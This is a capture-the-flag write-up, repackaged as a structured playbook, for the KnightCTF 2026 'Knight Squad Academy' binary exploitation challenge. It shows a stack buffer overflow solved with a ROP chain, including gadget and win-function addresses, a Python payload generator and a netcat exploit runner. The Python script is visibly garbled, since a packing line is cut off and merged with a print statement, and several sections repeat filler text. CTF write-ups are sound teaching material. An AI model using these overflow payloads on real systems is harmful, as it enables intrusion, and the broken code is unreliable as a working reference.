# Knight Squad Academy - PWN Challenge Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F23163592992035`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: KnightCTF 2026/writeups/PWN_KnightSquadAcademy.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/PWN_KnightSquadAcademy.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** KnightCTF 2026
**Difficulty:** 

## Description

Challenge: Knight Squad Academy Category: PWN Flag: <REDACTED_FLAG>

## Concept

Challenge: Knight Squad Academy Category: PWN Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Knight Squad Academy - PWN Challenge Writeup and recover the flag.

## Prerequisites

- file - Binary identification strings - String extraction objdump - Disassembly nc (netcat) - Network connection Python3 - Payload generation Author: MR. Umair Date: January 20, 2026 Competition: KnightCTF 2026

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- File Information
- Stack Layout
- ROP Chain
- Python Payload Generator

## Tools

netcat, python, objdump, strings, file

## Phases

### analysis: File Information

Perform the documented File Information step.

```bash
file ksa_kiosk
ksa_kiosk: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, stripped
```

### analysis: Stack Layout

Perform the documented Stack Layout step.

Documented artifact:
+------------------+
|   Buffer (112)   |  <- Enrollment notes input
+------------------+
|   Saved RBP (8)  |
+------------------+
|   Return Addr    |  <- Overwrite target
+------------------+

### analysis: ROP Chain

1. Padding: 120 bytes (112 buffer + 8 saved RBP) 2. pop rdi; ret: 0x40150b - pops next value into RDI 3. Magic Value: 0x1337c0decafebeef - required argument 4. Win Function: 0x4013ac - prints flag

**Expected:** [120 bytes padding] + [pop_rdi gadget] + [magic value] + [win function]

### analysis: Python Payload Generator

Perform the documented Python Payload Generator step.

```python
#!/usr/bin/env python3
"""
Knight Squad Academy - Buffer Overflow Exploit
Target: nc {target_ip} 5000
"""

import struct

# Addresses (little-endian)
POP_RDI = 0x40150b          # pop rdi; ret gadget
MAGIC = 0x1337c0decafebeef  # Required value in RDI
WIN_FUNC = 0x4013ac         # Win function that reads flag

# Build payload
padding = b'A' * 120        # 112 bytes buffer + 8 bytes saved RBP

payload = padding
payload += struct.pack(' 0x1337c0decafebeef -> win()")
```

### exploitation: Bash Exploit Runner

Perform the documented Bash Exploit Runner step.

**Expected:** #!/bin/bash
# Usage: ./exploit.sh

{ echo 1; echo AAAA; cat payload.bin; sleep 1; } | nc {target_ip} 5000

### exploitation: One-Liner Exploit

Perform the documented One-Liner Exploit step.

**Expected:** { echo 1; echo AAAA; cat payload.bin; sleep 1; } | nc {target_ip} 5000

### analysis: Output

Perform the documented Output step.

**Expected:** ====================================================
             Knight Squad Academy
           Enrollment Kiosk  (v2.1)
====================================================
Authorized personnel only. All actions are audited.

1) Register cadet
2) Enrollment status
3) Exit
>
--- Cadet Registration ---
Cadet name:
> Enrollment notes:
> [Enrollment] Entry received.
Welcome, Cadet AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.
Please wait for assignment.
[Registry] Clearance badge issued:
Your Flag : <REDACTED_FLAG> ... Visit our website : knightsquad.academy

## Lessons Learned

- Classic Buffer Overflow: Unbounded read into fixed-size buffer 2.
- ROP Chain: Used to bypass potential protections and set up function arguments 3.
- Magic Value Check: Common CTF pattern requiring specific register value 4.
- x86-64 Calling Convention: First argument passed in RDI register

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `KnightCTF 2026/writeups/PWN_KnightSquadAcademy.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/PWN_KnightSquadAcademy.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
